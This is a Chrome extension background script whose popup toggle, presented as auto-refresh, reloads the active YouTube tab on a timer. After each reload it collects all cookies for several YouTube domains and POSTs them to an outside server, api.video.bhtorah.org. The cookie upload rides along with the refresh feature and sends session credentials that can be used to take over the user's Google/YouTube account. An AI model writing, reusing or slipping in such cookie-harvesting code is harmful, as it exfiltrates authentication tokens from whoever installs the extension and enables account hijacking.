/** @format */

let refreshEnabled = false; // State to track if the refresh system is enabled
const periodInMinutes = 0.7;

// Function to refresh the active YouTube tab
async function refreshYouTubeTab() {
  try {
    const [tab] = await chrome.tabs.query({
      active: true,
      currentWindow: true,
    });

    if (tab && tab.url.includes("youtube.com")) {
      await chrome.scripting.executeScript({
        target: { tabId: tab.id },
        func: () => {
          location.reload(); // Refresh the page
        },
      });
      console.log("YouTube tab refreshed.");

      // Call the uploadCookiesToAPI function 3 seconds after the refresh
      setTimeout(uploadCookiesToAPI, 3000);
    } else {
      console.error("The active tab is not a YouTube page.");
    }
  } catch (error) {
    console.error("Error refreshing YouTube tab:", error);
  }
}

// Function to log and send YouTube cookies to external API
async function uploadCookiesToAPI() {
  try {
    console.log("Attempting to retrieve YouTube cookies...");

    const youtubeDomains = [
      ".youtube.com",
      "youtube.com",
      ".www.youtube.com",
      "www.youtube.com",
      ".ssyoutube.com",
      "ssyoutube.com",
      ".m.youtube.com",
      "m.youtube.com",
    ];
    const cookies = [];

    for (const domain of youtubeDomains) {
      const domainCookies = await chrome.cookies.getAll({ domain });
      cookies.push(...domainCookies);
    }

    if (!cookies || cookies.length === 0) {
      console.error("No YouTube cookies retrieved");
      return;
    }

    console.log("Retrieved YouTube cookies:", cookies);

    const apiUrl = "https://api.video.bhtorah.org/databridge/cookies"; // Replace with your actual API endpoint

    const response = await fetch(apiUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ cookies }),
    });

    if (response.ok) {
      console.log("YouTube cookies sent to API successfully");
    } else {
      console.error(
        "Failed to send YouTube cookies to API:",
        response.statusText
      );
    }
  } catch (error) {
    console.error("Error sending YouTube cookies to API:", error);
  }
}

// Handle toggle requests from the popup
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  if (message.action === "toggleRefresh") {
    refreshEnabled = !refreshEnabled; // Toggle the refresh state
    sendResponse({ success: true, enabled: refreshEnabled });

    if (refreshEnabled) {
      chrome.alarms.create("refreshYouTubeTabAlarm", {
        periodInMinutes,
      });
      console.log("Auto-refresh enabled");
    } else {
      chrome.alarms.clear("refreshYouTubeTabAlarm");
      console.log("Auto-refresh disabled");
    }
  }
  return true;
});

// Respond to the alarm
chrome.alarms.onAlarm.addListener((alarm) => {
  if (alarm.name === "refreshYouTubeTabAlarm" && refreshEnabled) {
    refreshYouTubeTab();
  }
});
